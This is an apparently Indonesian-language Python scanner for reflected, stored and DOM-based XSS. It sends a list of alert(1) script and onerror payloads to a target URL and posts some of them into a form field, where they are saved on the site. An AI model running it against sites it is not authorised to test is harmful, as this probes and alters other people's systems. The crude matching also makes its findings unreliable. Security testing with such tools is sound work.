import urllib.parse
import urllib.request
import urllib.error
from datetime import datetime

def ambil_payload():
    try:
        with open("dot/payload_xss.txt", "r", encoding="utf-8") as f:
            return [baris.strip() for baris in f if baris.strip()]
    except:
        return [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "\"><script>alert(1)</script>",
            "'><img src=x onerror=alert(1)>"
        ]

def cek(url, jenis):
    payloads = ambil_payload()
    hasil = []

    if jenis == "1":
        hasil = cek_reflected(url, payloads)
    elif jenis == "2":
        hasil = cek_stored(url, payloads)
    elif jenis == "3":
        hasil = cek_dom(url)
    else:
        print("Jenis tidak dikenal.")
        return

    simpan_hasil(url, jenis, hasil)

def cek_reflected(url, payloads):
    print("\nMengecek Reflected XSS...")
    rentan = []
    for p in payloads:
        try:
            alamat = f"{url}{urllib.parse.quote(p, safe='')}"
            req = urllib.request.Request(alamat, headers={"User-Agent": "Mozilla/5.0"})
            res = urllib.request.urlopen(req, timeout=8)
            isi = res.read().decode("utf-8", errors="ignore").lower()
            pl = p.lower()
            if pl in isi or ("script" in pl and "alert" in isi) or "onerror" in isi:
                print(f"✅ Ditemukan: {p}")
                rentan.append(p)
        except Exception as e:
            continue
    if not rentan:
        print("❌ Tidak ditemukan celah Reflected XSS.")
    return rentan

def cek_stored(url, payloads):
    print("\nMengecek Stored XSS...")
    kolom = input("Nama kolom formulir (misal comment): ").strip()
    rentan = []
    for p in payloads[:3]:
        try:
            data = urllib.parse.urlencode({kolom: p}).encode()
            req = urllib.request.Request(url, data=data, headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": "Mozilla/5.0"
            })
            urllib.request.urlopen(req, timeout=10)
            cek_ulang = urllib.request.urlopen(url, timeout=8)
            isi = cek_ulang.read().decode("utf-8", errors="ignore").lower()
            if p.lower() in isi:
                print(f"✅ Tersimpan: {p}")
                rentan.append(p)
        except Exception as e:
            continue
    if not rentan:
        print("❌ Tidak ditemukan celah Stored XSS.")
    return rentan

def cek_dom(url):
    print("\nMengecek DOM-Based XSS...")
    pola = ["document.location", "location.hash", "innerHTML", "eval(", "document.write"]
    temuan = []
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        res = urllib.request.urlopen(req, timeout=8)
        isi = res.read().decode("utf-8", errors="ignore")
        for p in pola:
            if p in isi:
                print(f"⚠️ Pola berbahaya: {p}")
                temuan.append(p)
        if "#" in url:
            print("⚠️ Menggunakan tanda # → indikator kuat DOM XSS")
    except Exception as e:
        print("Gagal terhubung:", str(e))
    if not temuan:
        print("❌ Tidak ada indikator jelas DOM XSS.")
    return temuan

def simpan_hasil(url, jenis, data):
    lokasi = "doc/hasil_xss.txt"
    nama_jenis = {"1":"Reflected", "2":"Stored", "3":"DOM-Based"}.get(jenis, "Lainnya")
    with open(lokasi, "a", encoding="utf-8") as f:
        f.write(f"\nWaktu: {datetime.now()}\n")
        f.write(f"URL: {url}\n")
        f.write(f"Jenis: {nama_jenis} XSS\n")
        if data:
            f.write("Hasil: RENTAN\n")
            for i in data:
                f.write(f"- {i}\n")
        else:
            f.write("Hasil: Tidak ditemukan celah dasar\n")
        f.write("-" * 50 + "\n")
    print(f"\nHasil disimpan ke: {lokasi}")
